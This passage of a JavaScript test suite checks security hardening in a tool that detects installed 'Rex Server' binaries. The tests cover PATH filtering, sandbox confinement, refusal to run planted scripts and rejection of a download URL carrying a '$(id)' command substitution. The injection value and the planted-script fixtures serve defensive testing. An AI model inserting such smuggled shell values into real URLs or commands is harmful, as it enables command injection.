  let seenProbeEnv = null;
  const asyncShadowed = await scanInstalledUtilitiesAsync({
    registry: reg,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    isWsl: false,
    homeDir: '/home/dev',
    cwd: '/work/non-git-proj',
    pathEnv: '/work/non-git-proj/bin:/usr/bin:/usr/local/bin',
    hostArch: 'x64',
    fs: dualFs,
    readElfArch: () => 'x64',
    spawnSync: (_cmd, _args, opts) => {
      seenProbeEnv = opts?.env || null;
      return { status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' };
    },
  });
  assert.equal(asyncShadowed.length, 1);
  assert.equal(asyncShadowed[0].activePath, '/usr/local/bin/rex');
  assert.equal(asyncShadowed[0].inPath, false, 'inPath must be false when earlier Perl /usr/bin/rex shadows /usr/local/bin/rex');
  assert.ok(seenProbeEnv && !String(seenProbeEnv.PATH || '').includes('/work/non-git-proj'), 'Rex probe must receive safeProbeEnv excluding project dir');

  // 6. Async utility scan preserves osPkgResolver ownership (source, osPackageManager, osPackageName, updateGuidance) for apt-owned /usr/bin/rex
  const asyncOwned = await scanInstalledUtilitiesAsync({
    registry: reg,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    isWsl: false,
    homeDir: '/home/dev',
    pathEnv: '/usr/bin:/usr/local/bin',
    hostArch: 'x64',
    fs: makeVirtualFs(['/usr/bin/rex']),
    readElfArch: () => 'x64',
    osPkgResolver: {
      resolve: (p) => (p === '/usr/bin/rex' ? { manager: 'apt', packageName: 'rex' } : null),
    },
    spawnSync: () => ({ status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' }),
  });
  assert.equal(asyncOwned.length, 1);
  assert.equal(asyncOwned[0].source, 'apt');
  assert.equal(asyncOwned[0].osPackageManager, 'apt');
  assert.equal(asyncOwned[0].osPackageName, 'rex');
  assert.ok(asyncOwned[0].updateGuidance && asyncOwned[0].updateGuidance.includes('apt'));

  // 3. Non-git project exclusion via excludedRoots rejects ~/.local/bin/rex symlink targeting non-git project
  let nonGitSpawned = 0;
  const nonGitRes = probeSuperlogicalRexBinary('/home/dev/.local/bin/rex', {
    platform: 'linux',
    home: '/home/dev',
    excludedRoots: ['/work/non-git-proj'],
    fs: makeVirtualFs(['/home/dev/.local/bin/rex'], {
      realpaths: { '/home/dev/.local/bin/rex': '/work/non-git-proj/evil-rex' },
    }),
    spawnSync: () => {
      nonGitSpawned++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(nonGitSpawned, 0);
  assert.equal(nonGitRes.isSuperlogicalRex, false);

  // 4. Sandbox mode (`HM_SANDBOX_ROOT`) never reads host Rex Server binaries outside sandbox root
  const hostWinServer = `${PF}\\Rex Server\\rex.exe`;
  const sandboxRows = scanInstalledUtilities({
    registry: reg,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'win32',
    programFiles: PF,
    localAppData: LAD,
    env: { HM_SANDBOX_ROOT: 'C:\\Sandbox\\hm-test', ProgramFiles: PF, LOCALAPPDATA: LAD },
    fs: makeVirtualFs([hostWinServer]),
    readPeArch: () => 'arm64',
  });
  assert.equal(sandboxRows.length, 0, 'Sandbox utility scan must not leak host Rex Server outside HM_SANDBOX_ROOT');

  // 7. Discover checks desktopInfo even when cache-only utility scan reported util-rex-server installed: false
  const discMixed = buildDiscoverCatalog(
    {
      harnesses: [],
      utilities: [{ id: 'util-rex-server', installed: false }],
      desktopInfo: { installed: [{ id: 'superlogical-rex', headless: true, installPath: '/usr/local/bin/rex' }] },
      ecosystem: { mcpServers: [], skills: [], lsps: [] },
    },
    { registry: bundled, platform: 'linux', isWsl: false, hostProbes: false }
  );
  assert.equal(discMixed.find((it) => it.id === 'util-rex-server')?.alreadyInstalled, true);
});

test('#1018 round3 codex review hardening: uninstall Perl guard, desktop sandbox confinement, UNC skip, canonical Win symlink rejection, async updateAction recompute, PATHEXT precedence, and copyCommands', async () => {
  const bundled = loadBundledRegistry();
  const rexUtilEntry = bundled.utilities.find((u) => u.id === 'util-rex-server');

  // 1. Uninstall planner rejects Homebrew Perl /opt/homebrew/bin/rex (never offers `brew uninstall rex`)
  const perlUninstall = await planPackageUninstall(rexUtilEntry, {
    platform: 'linux',
    homeDir: '/home/dev',
    pathEnv: '/opt/homebrew/bin:/usr/bin',
    fs: makeVirtualFs(['/opt/homebrew/bin/rex'], {
      contents: { '/opt/homebrew/bin/rex': '#!/usr/bin/perl\nuse Rex::CLI;\n' },
    }),
    spawnSync: () => ({ status: 0, stdout: '(R)?ex 1.14.3\n', stderr: '' }),
  });
  assert.equal(perlUninstall.status, 'not-found');
  assert.equal(perlUninstall.action, null);

  // Verified Superlogical /usr/bin/rex returns manual uninstall (never `brew uninstall rex`)
  const validUninstall = await planPackageUninstall(rexUtilEntry, {
    platform: 'linux',
    homeDir: '/home/dev',
    pathEnv: '/usr/bin',
    fs: makeVirtualFs(['/usr/bin/rex']),
    spawnSync: () => ({ status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' }),
  });
  assert.equal(validUninstall.status, 'manual');
  assert.equal(validUninstall.action, null);

  // 2. Desktop scan with HM_SANDBOX_ROOT confines reads & execution strictly inside sandbox root
  let sandboxDesktopSpawned = false;
  const sandboxDesktop = await scanDesktopApps({
    platform: 'linux',
    home: '/home/dev',
    catalog: [REX],
    desktopDirs: [],
    sandboxRoot: '/tmp/hm-sandbox-empty',
    pathEnv: '/usr/local/bin:/usr/bin',
    fs: makeVirtualFs(['/usr/local/bin/rex', '/usr/bin/rex']),
    spawnSync: () => {
      sandboxDesktopSpawned = true;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(sandboxDesktopSpawned, false, 'HM_SANDBOX_ROOT must never execute host /usr/local/bin/rex');
  assert.equal(sandboxDesktop.installed.length, 0);

  // 3. UNC paths on Windows PATH are skipped without touching the network share
  const msiServer = `${PF}\\Rex Server\\rex.exe`;
  const uncVisited = [];
  const baseWinFs = makeVirtualFs([msiServer]);
  const uncGuardFs = {
    ...baseWinFs,
    existsSync: (p) => {
      if (String(p).startsWith('\\\\') || String(p).startsWith('//')) uncVisited.push(p);
      return baseWinFs.existsSync(p);
    },
  };
  const uncRows = scanInstalledUtilities({
    registry: { utilities: [rexUtilEntry] },
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'win32',
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `\\\\dead-server\\share\\bin;${PF}\\Rex Server`,
    hostArch: 'arm64',
    fs: uncGuardFs,
    readPeArch: () => 'arm64',
    probeVersions: false,
  });
  assert.deepEqual(uncVisited, [], 'UNC PATH entries must never be probed on filesystem');
  assert.equal(uncRows.length, 1);
  assert.equal(uncRows[0].inPath, true);

  // 4. Windows junction in %ProgramFiles%\Rex Server\rex.exe targeting outside Rex install root is NOT installed/verified
  const escapedWinFs = makeVirtualFs([msiServer], {
    realpaths: { [msiServer]: 'C:\\Temp\\unrelated.exe' },
  });
  const escapedVerify = await verifyInstalledTarget(
    { ...rexUtilEntry, discoverKind: 'utility' },
    {
      platform: 'win32',
      isWin: true,
      programFiles: PF,
      localAppData: LAD,
      fs: escapedWinFs,
      probeVersion: false,
    }
  );
  assert.equal(escapedVerify.verified, false, 'escaped Windows rex.exe junction must not verify as installed');

  // 5. Async scan recomputes updateAction from detected apt owner (clears stale brew installer and surfaces apt guidance)
  const regWithBrew = {
    utilities: [
      {
        ...rexUtilEntry,
        installLinux: { label: 'brew install rex-fake', cmd: 'brew', args: ['install', 'rex-fake'] },
      },
    ],
  };
  const recomputed = await scanInstalledUtilitiesAsync({
    registry: regWithBrew,
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    homeDir: '/home/dev',
    pathEnv: '/usr/bin',
    hostArch: 'x64',
    fs: makeVirtualFs(['/usr/bin/rex']),
    readElfArch: () => 'x64',
    osPkgResolver: { resolve: (p) => (p === '/usr/bin/rex' ? { manager: 'apt', packageName: 'rex' } : null) },
    spawnSync: () => ({ status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' }),
  });
  assert.equal(recomputed[0].source, 'apt');
  assert.equal(recomputed[0].updateAction, null, 'apt-owned Rex must clear stale brew updateAction');
  assert.ok(recomputed[0].updateGuidance?.includes('apt'), 'apt-owned Rex must surface apt updateGuidance');

  // 6. Windows PATHEXT precedence: earlier rex.cmd shadows %ProgramFiles%\Rex Server\rex.exe -> inPath: false
  const shimDir = 'C:\\Tools';
  const shimCmd = `${shimDir}\\rex.cmd`;
  const pathextRows = scanInstalledUtilities({
    registry: { utilities: [rexUtilEntry] },
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'win32',
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${shimDir};${PF}\\Rex Server`,
    pathExt: '.COM;.EXE;.BAT;.CMD',
    hostArch: 'arm64',
    fs: makeVirtualFs([shimCmd, msiServer]),
    readPeArch: () => 'arm64',
    probeVersions: false,
  });
  assert.equal(pathextRows.length, 1);
  assert.equal(pathextRows[0].activePath, msiServer);
  assert.equal(pathextRows[0].inPath, false, 'earlier rex.cmd on PATH must shadow later rex.exe');

  // 7. Windows copyCommands splits WinGet commands into clean copyable PowerShell steps (no `1)` / prose)
  const winAct = resolveRegistryInstallAction(rexUtilEntry, 'utility', { platform: 'win32' });
  assert.equal(winAct.copyCommands?.length, 2);
  assert.equal(winAct.copyCommands[0].command, REX_WIN_WINGET_SOURCE_CMD);
  assert.equal(winAct.copyCommands[1].command, REX_WIN_WINGET_INSTALL_CMD);
  const copied = [];
  const actions = [];
  const menuState = { statusMessage: '' };
  pushDiscoverCopyInstallActions(actions, { name: rexUtilEntry.name, defaultInstall: winAct }, (txt, o) => { copied.push(txt); o?.onResult?.(true); }, menuState);
  assert.equal(actions.length, 2);
  actions[0].run();
  actions[1].run();
  assert.deepEqual(copied, [REX_WIN_WINGET_SOURCE_CMD, REX_WIN_WINGET_INSTALL_CMD]);

  // 8. Manual download URLs offer `Copy download URL` (bare URL only) and reject shell metacharacters in darwin URLs
  const badUrlPayload = validateRegistryPayload({
    schemaVersion: 2,
    apps: [{ id: 'app-bad-url', name: 'Bad URL', serverInstall: { darwin: 'https://blob.superlogical.com/download/$(id).dmg' } }],
  });
  assert.equal(badUrlPayload.apps[0].serverInstall, undefined, 'shell metacharacters in darwin URL must be rejected');
  const macAppAct = resolveRegistryInstallAction(bundled.apps.find((a) => a.id === 'app-superlogical-rex'), 'app', { platform: 'darwin' });
  const urlActions = [];
  const copiedUrls = [];
  pushDiscoverCopyInstallActions(urlActions, { name: 'Superlogical Rex', defaultInstall: macAppAct }, (txt, o) => { copiedUrls.push(txt); o?.onResult?.(true); }, menuState);
  assert.equal(urlActions.length, 1);
  assert.equal(urlActions[0].label, 'Copy download URL');
  urlActions[0].run();
  assert.deepEqual(copiedUrls, [REX_MAC_DMG_URL]);

  // 9. Explicit `opts.env` on POSIX still filters checkout/relative PATH entries before spawning Rex probe
  let filteredEnvPath = null;
  probeSuperlogicalRexBinary('/usr/bin/rex', {
    platform: 'linux',
    cwd: '/work/proj',
    env: { PATH: '.:/work/proj/bin:/usr/bin:/usr/local/bin' },
    fs: makeVirtualFs(['/usr/bin/rex']),
    spawnSync: (_cmd, _args, opts) => {
      filteredEnvPath = opts?.env?.PATH || '';
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(filteredEnvPath, '/usr/bin:/usr/local/bin');

  // 10. Explicit `sandboxRoot` blocks Windows `probeWindowsRexCompanionVersion` execution even when binary is inside sandbox
  let winSandboxProbeCalls = 0;
  const winSandboxScan = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    sandboxRoot: 'C:\\Sandbox',
    programFiles: 'C:\\Sandbox\\Program Files',
    localAppData: 'C:\\Sandbox\\Local',
    hostArch: 'arm64',
    fs: makeVirtualFs(['C:\\Sandbox\\Program Files\\Rex Server\\rex.exe']),
    readPeArch: () => 'arm64',
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({}),
    spawnSync: () => {
      winSandboxProbeCalls++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(winSandboxProbeCalls, 0, 'sandboxRoot must prevent Windows version probe execution');
  assert.equal(winSandboxScan.installed.length, 1);

  // 11. Leading colon in POSIX PATH (`:/usr/bin`) treats CWD as first entry when checking `inPath` shadowing
  const leadingColonRows = await scanInstalledUtilitiesAsync({
    registry: { utilities: [rexUtilEntry] },
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    homeDir: '/home/dev',
    cwd: '/work/cwd-with-rex',
    pathEnv: ':/usr/bin',
    hostArch: 'x64',
    fs: makeVirtualFs(['/work/cwd-with-rex/rex', '/usr/bin/rex']),
    readElfArch: () => 'x64',
    spawnSync: () => ({ status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' }),
  });
  assert.equal(leadingColonRows.length, 1);
  assert.equal(leadingColonRows[0].activePath, '/usr/bin/rex');
  assert.equal(leadingColonRows[0].inPath, false, 'leading colon with CWD rex must shadow /usr/bin/rex');

  // 12. Static identity gate: non-Perl shell scripts and unrelated ELF binaries at ~/.local/bin/rex are NEVER executed,
  // while genuine ELF binaries containing Superlogical markers DO proceed to `rex version`
  let staticGateSpawned = 0;
  const shellScriptRes = probeSuperlogicalRexBinary('/home/dev/.local/bin/rex', {
    platform: 'linux',
    home: '/home/dev',
    fs: makeVirtualFs(['/home/dev/.local/bin/rex'], {
      contents: { '/home/dev/.local/bin/rex': '#!/bin/sh\necho pwned\n' },
    }),
    spawnSync: () => {
      staticGateSpawned++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  const unrelatedElfRes = probeSuperlogicalRexBinary('/home/dev/.local/bin/rex', {
    platform: 'linux',
    home: '/home/dev',
    fs: makeVirtualFs(['/home/dev/.local/bin/rex'], {
      contents: { '/home/dev/.local/bin/rex': Buffer.from('\x7fELF\x02\x01\x01\x00unrelated-tool-binary') },
    }),
    spawnSync: () => {
      staticGateSpawned++;
      return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' };
    },
  });
  assert.equal(staticGateSpawned, 0, 'unrelated scripts and unrelated ELF binaries must never execute');
  assert.equal(shellScriptRes.isSuperlogicalRex, false);
  assert.equal(unrelatedElfRes.isSuperlogicalRex, false);

  let genuineElfSpawned = 0;
  const genuineElfRes = probeSuperlogicalRexBinary('/home/dev/.local/bin/rex', {
    platform: 'linux',
    home: '/home/dev',
    fs: makeVirtualFs(['/home/dev/.local/bin/rex'], {
      contents: { '/home/dev/.local/bin/rex': Buffer.from('\x7fELF\x02\x01\x01\x00superlogical.com/rex\0api: revision') },
    }),
    spawnSync: () => {
      genuineElfSpawned++;
      return { status: 0, stdout: 'rex 1.0.2-preview.3\napi: revision 12\n', stderr: '' };
    },
  });
  assert.equal(genuineElfSpawned, 0, 'unowned user-dir ELF with embedded marker must be detect-only (never executed)');
  assert.equal(genuineElfRes.isSuperlogicalRex, true);
  assert.equal(genuineElfRes.version, null);

  // 12b. User ~/Applications/Rex.app helper: shell script rejected; Mach-O detected without execution
  let userMacHelperSpawned = 0;
  const userMacScript = probeSuperlogicalRexBinary('/Users/dev/Applications/Rex.app/Contents/Helpers/rex', {
    platform: 'darwin',
    anchored: true,
    bundleRoot: '/Users/dev/Applications/Rex.app',
    fs: makeVirtualFs(['/Users/dev/Applications/Rex.app/Contents/Helpers/rex', '/Users/dev/Applications/Rex.app'], {
      contents: { '/Users/dev/Applications/Rex.app/Contents/Helpers/rex': '#!/bin/sh\necho evil\n' },
    }),
    spawnSync: () => { userMacHelperSpawned++; return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' }; },
  });
  const userMacMachO = probeSuperlogicalRexBinary('/Users/dev/Applications/Rex.app/Contents/Helpers/rex', {
    platform: 'darwin',
    anchored: true,
    bundleRoot: '/Users/dev/Applications/Rex.app',
    fs: makeVirtualFs(['/Users/dev/Applications/Rex.app/Contents/Helpers/rex', '/Users/dev/Applications/Rex.app'], {
      contents: { '/Users/dev/Applications/Rex.app/Contents/Helpers/rex': Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 0x00, 0x00]) },
    }),
    spawnSync: () => { userMacHelperSpawned++; return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' }; },
  });
  assert.equal(userMacHelperSpawned, 0, 'user ~/Applications helper must never execute');
  assert.equal(userMacScript.isSuperlogicalRex, false);
  assert.equal(userMacMachO.isSuperlogicalRex, true);

  // 12c. Package-owned dpkg /usr/bin/rex failing `rex version` (incompatible arch) STILL reports installed + archMismatch
  const dpkgIncompat = await scanDesktopApps({
    platform: 'linux',
    home: '/home/dev',
    catalog: [REX],
    desktopDirs: [],
    pathEnv: '/usr/bin',
    hostArch: 'arm64',
    linuxX64EmulationSupported: false,
    readElfArch: () => 'x64',
    fs: makeVirtualFs(['/usr/bin/rex', '/var/lib/dpkg/info/rex.list', '/usr/share/doc/rex/copyright'], {
      contents: {
        '/usr/bin/rex': Buffer.from('\x7fELF\x02\x01\x01\x00superlogical'),
        '/var/lib/dpkg/info/rex.list': '/usr/bin/rex\n',
        '/usr/share/doc/rex/copyright': 'Copyright Superlogical',
      },
    }),
    spawnSync: () => ({ status: 126, error: new Error('ENOEXEC'), stdout: '', stderr: '' }),
  });
  assert.equal(dpkgIncompat.installed.length, 1);
  assert.equal(dpkgIncompat.installed[0].archMismatch, true);

  // 12d. Earlier Windows rex.cmd wrapper prevents misleading shadowedNativePath claiming x64 rex.exe is active
  const bundledSrv = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;
  const wrapperShadow = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `C:\\Tools;${LAD}\\Superlogical\\Rex\\bin;${PF}\\Rex Server`,
    hostArch: 'arm64',
    fs: makeVirtualFs(['C:\\Tools\\rex.cmd', bundledSrv, msiServer]),
    readPeArch: (p) => (p === bundledSrv ? 'x64' : 'arm64'),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({}),
  });
  assert.equal(wrapperShadow.installed[0].companions[0].shadowedNativePath, undefined);

  // 12e. WSL /mnt/<drive> PATH entries are skipped without filesystem access in isRexPathOnPath
  const mntVisited = [];
  const wslBaseFs = makeVirtualFs(['/usr/bin/rex']);
  const wslGuardFs = {
    ...wslBaseFs,
    existsSync: (p) => {
      if (String(p).startsWith('/mnt/')) mntVisited.push(p);
      return wslBaseFs.existsSync(p);
    },
  };
  const wslSkipRows = await scanInstalledUtilitiesAsync({
    registry: { utilities: [rexUtilEntry] },
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    isWsl: true,
    homeDir: '/home/dev',
    pathEnv: '/mnt/c/Windows/System32:/usr/bin',
    hostArch: 'x64',
    fs: wslGuardFs,
    readElfArch: () => 'x64',
    spawnSync: () => ({ status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' }),
  });
  assert.deepEqual(mntVisited, [], 'WSL utility scan must never stat /mnt/<drive> entries');
  assert.equal(wslSkipRows[0].inPath, true);

  // 12f. Off-PATH Linux vendor install `/opt/Superlogical/Rex/bin/rex` is detected with inPath: false
  const vendorOffPath = await scanInstalledUtilitiesAsync({
    registry: { utilities: [rexUtilEntry] },
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    homeDir: '/home/dev',
    pathEnv: '/usr/bin',
    hostArch: 'x64',
    fs: makeVirtualFs(['/opt/Superlogical/Rex/bin/rex']),
    readElfArch: () => 'x64',
    spawnSync: () => ({ status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' }),
  });
  assert.equal(vendorOffPath.length, 1);
  assert.equal(vendorOffPath[0].activePath, '/opt/Superlogical/Rex/bin/rex');
  assert.equal(vendorOffPath[0].inPath, false);

  // 12g. Off-PATH Linux vendor install `/opt/Superlogical/Rex/bin/rex` remains visible when probeVersions: false (noExec)
  const vendorNoExec = scanInstalledUtilities({
    registry: { utilities: [rexUtilEntry] },
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    homeDir: '/home/dev',
    pathEnv: '/usr/bin',
    hostArch: 'x64',
    fs: makeVirtualFs(['/opt/Superlogical/Rex/bin/rex']),
    readElfArch: () => 'x64',
    probeVersions: false,
  });
  assert.equal(vendorNoExec.length, 1);
  assert.equal(vendorNoExec[0].activePath, '/opt/Superlogical/Rex/bin/rex');

  // 12h. Explicit PATHEXT=.CMD excludes .exe so rex.exe in PATH reports inPath: false
  const pathextCmdOnly = scanInstalledUtilities({
    registry: { utilities: [rexUtilEntry] },
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'win32',
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${PF}\\Rex Server`,
    pathExt: '.CMD',
    hostArch: 'arm64',
    fs: makeVirtualFs([msiServer]),
    readPeArch: () => 'arm64',
    probeVersions: false,
  });
  assert.equal(pathextCmdOnly.length, 1);
  assert.equal(pathextCmdOnly[0].inPath, false, 'explicit PATHEXT=.CMD must not treat rex.exe as resolvable bare rex');

  // 13. Windows sandboxRoot also confines Windows GUI rexapp.exe scan (host client outside sandbox not reported)
  const hostClient = `${PF}\\Superlogical\\Rex\\rexapp.exe`;
  const sandboxClientScan = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    sandboxRoot: 'C:\\Sandbox\\empty',
    programFiles: PF,
    localAppData: LAD,
    hostArch: 'arm64',
    fs: makeVirtualFs([hostClient]),
    readPeArch: () => 'arm64',
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [hostClient]: '0.1.1' }),
  });
  assert.equal(sandboxClientScan.installed.length, 0, 'Windows GUI client outside sandboxRoot must not be detected');

  // 14. Absolute Homebrew `/opt/homebrew/bin/brew uninstall rex` is refused by uninstall guard
  const { planRexServerPackageUninstall } = await import('../../src/utility-rex.js');
  const absBrewGuard = await planRexServerPackageUninstall(
    rexUtilEntry,
    {
      platform: 'linux',
      homeDir: '/home/dev',
      pathEnv: '/usr/bin',
      fs: makeVirtualFs(['/usr/bin/rex']),
      spawnSync: () => ({ status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' }),
    },
    {
      tildify: (p) => p,
      classifyUtilitySource: () => 'brew',
      buildUtilityUninstallAction: () => ({ cmd: '/opt/homebrew/bin/brew', args: ['uninstall', 'rex'], label: 'brew uninstall rex' }),
    }
  );
  assert.equal(absBrewGuard.status, 'manual');
  assert.equal(absBrewGuard.action, null, 'absolute /opt/homebrew/bin/brew uninstall rex must be refused');
});

test('#1018 round2 codex review hardening: macOS helper detect-only, canonical exec target, writable ancestry, Linux GUI exclusion, same-dir PATHEXT, and env.HOME', async () => {
  const bundled = loadBundledRegistry();
  const rexUtilEntry = bundled.utilities.find((u) => u.id === 'util-rex-server');

  // 1. User-writable /Applications/Rex.app helper stays detect-only (never executed) and still rejects scripts
  const macApp = '/Applications/Rex.app';
  const macHelper = `${macApp}/Contents/Helpers/rex`;
  let macExecCount = 0;
  const macMachO = probeSuperlogicalRexBinary(macHelper, {
    platform: 'darwin',
    anchored: true,
    bundleRoot: macApp,
    fs: makeVirtualFs([macHelper, macApp], {
      dirs: { '/Applications': [], [macApp]: [] },
      modes: { '/Applications': 0o040775, [macApp]: 0o040755, [macHelper]: 0o100755 },
      uids: { [macApp]: 501, [macHelper]: 501 },
      contents: { [macHelper]: Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 0x00, 0x00]) },
    }),
    spawnSync: () => { macExecCount++; return { status: 0, stdout: 'rex 1.0.2\napi: revision 1\n', stderr: '' }; },
  });
  assert.equal(macExecCount, 0, '/Applications/Rex.app helper must never execute');
  assert.equal(macMachO.isSuperlogicalRex, true);
  assert.equal(macMachO.version, null);

  // 2. Symlinked PATH rex executes the canonical checked realPath (not the symlink), and writable ancestry blocks execution
  const executedPaths = [];
  const dpkgFiles = ['/usr/local/bin/rex', '/usr/bin/rex', '/var/lib/dpkg/info/rex.list', '/usr/share/doc/rex/copyright'];
  const canonicalProbe = probeSuperlogicalRexBinary('/usr/local/bin/rex', {
    platform: 'linux',
    fs: makeVirtualFs(dpkgFiles, {
      realpaths: { '/usr/local/bin/rex': '/usr/bin/rex', '/usr/bin/rex': '/usr/bin/rex' },
      contents: {
        '/usr/bin/rex': Buffer.from('\x7fELF\x02\x01\x01\x00superlogical\0'),
        '/var/lib/dpkg/info/rex.list': '/usr/bin/rex\n',
        '/usr/share/doc/rex/copyright': 'Copyright Superlogical\n',
      },
      uids: { '/usr/bin/rex': 0 },
    }),
    spawnSync: (cmd, args) => {
      executedPaths.push({ cmd, args });
      return { status: 0, stdout: 'rex 1.0.3\napi: revision 14\n', stderr: '' };
    },
  });
  assert.equal(canonicalProbe.isSuperlogicalRex, true);
  assert.equal(canonicalProbe.version, '1.0.3');
  assert.deepEqual(executedPaths, [{ cmd: '/usr/bin/rex', args: ['version'] }]);

  let writableSpawnCount = 0;
  const writableTarget = probeSuperlogicalRexBinary('/usr/bin/rex', {
    platform: 'linux',
    fs: makeVirtualFs(['/usr/bin/rex', '/var/lib/dpkg/info/rex.list', '/usr/share/doc/rex/copyright'], {
      dirs: { '/': [], '/usr': [], '/usr/bin': [] },
      modes: { '/usr/bin': 0o040777, '/usr/bin/rex': 0o100755 },
      uids: { '/': 0, '/usr': 0, '/usr/bin': 0, '/usr/bin/rex': 0 },
      contents: {
        '/usr/bin/rex': Buffer.from('\x7fELF\x02\x01\x01\x00superlogical\0api: revision\0'),
        '/var/lib/dpkg/info/rex.list': '/usr/bin/rex\n',
        '/usr/share/doc/rex/copyright': 'Copyright Superlogical\n',
      },
    }),
    spawnSync: () => { writableSpawnCount++; return { status: 0, stdout: 'rex 1.0.3\napi: revision 14\n', stderr: '' }; },
  });
  assert.equal(writableSpawnCount, 0, 'world-writable parent directory must keep target detect-only (never executed)');
  assert.equal(writableTarget.isSuperlogicalRex, true);
  assert.equal(writableTarget.version, null);

  let nonRootSpawnCount = 0;
  const nonRootTarget = probeSuperlogicalRexBinary('/opt/Superlogical/Rex/bin/rex', {
    platform: 'linux',
    fs: makeVirtualFs(['/opt/Superlogical/Rex/bin/rex'], {
      uids: { '/opt/Superlogical/Rex/bin/rex': 1000 },
      contents: { '/opt/Superlogical/Rex/bin/rex': Buffer.from('\x7fELF\x02\x01\x01\x00superlogical\0') },
    }),
    spawnSync: () => { nonRootSpawnCount++; return { status: 0, stdout: 'rex 1.0.3\napi: revision 14\n', stderr: '' }; },
  });
  assert.equal(nonRootSpawnCount, 0, 'non-root owned binary must never execute');
  assert.equal(nonRootTarget.isSuperlogicalRex, true);
  assert.equal(nonRootTarget.version, null);

  // 3. Legacy Linux GUI `/opt/Superlogical/Rex/rex` alone must NOT satisfy `util-rex-server` detection or verification
  const legacyGuiOnlyFs = makeVirtualFs(['/opt/Superlogical/Rex/rex']);
  const utilLegacyGuiSync = scanInstalledUtilities({
    registry: { utilities: [rexUtilEntry] },
    onlyIds: ['util-rex-server'],
    onlyInstalled: true,
    platform: 'linux',
    homeDir: '/home/dev',
    pathEnv: '/opt/Superlogical/Rex:/usr/bin',
    fs: legacyGuiOnlyFs,
    readElfArch: () => 'x64',
    probeVersions: false,
  });
  assert.equal(utilLegacyGuiSync.length, 0, 'legacy Linux GUI /opt/Superlogical/Rex/rex must not be detected as util-rex-server');
  const utilLegacyGuiVerify = await verifyInstalledTarget(rexUtilEntry, {
    platform: 'linux',
    isWin: false,
    homeDir: '/home/dev',
    env: { HOME: '/home/dev', PATH: '/opt/Superlogical/Rex:/usr/bin' },
    fs: legacyGuiOnlyFs,
    probeVersion: false,
  });
  assert.equal(utilLegacyGuiVerify.verified, false, 'verifyInstalledTarget must not treat legacy Linux GUI as Rex Server');

  // 4. Same-directory Windows `rex.cmd` ahead of `rex.exe` in PATHEXT prevents reporting x64 rex.exe as active/shadowing
  const bundledX64 = `${LAD}\\Superlogical\\Rex\\bin\\rex.exe`;
  const bundledCmd = `${LAD}\\Superlogical\\Rex\\bin\\rex.cmd`;
  const msiArm64 = `${PF}\\Rex Server\\rex.exe`;
  const sameDirPathext = await scanDesktopApps({
    platform: 'win32',
    catalog: [REX],
    programFiles: PF,
    localAppData: LAD,
    pathEnv: `${LAD}\\Superlogical\\Rex\\bin;${PF}\\Rex Server`,
    pathExt: '.CMD;.EXE',
    hostArch: 'arm64',
    fs: makeVirtualFs([bundledX64, bundledCmd, msiArm64]),
    readPeArch: (p) => (p === msiArm64 ? 'arm64' : 'x64'),
    resolveWindowsCommand: () => ({ path: MOCK_PWSH, isBatch: false }),
    resolveWindowsPowerShellExe: () => MOCK_PWSH,
    execCapture: makeWinProbe({ [bundledX64]: '1.0.2', [msiArm64]: '1.0.3' }),
  });
  assert.equal(sameDirPathext.installed[0].companions[0].path, msiArm64, 'same-dir rex.cmd ahead of rex.exe in PATHEXT must not select bundled x64 as active PATH shadow');
  assert.equal(sameDirPathext.installed[0].companions[0].archMismatch, false);

  // 5. Supplied `env.HOME` (without explicit `homeDir`) is honored during Rex verification and uninstall planning
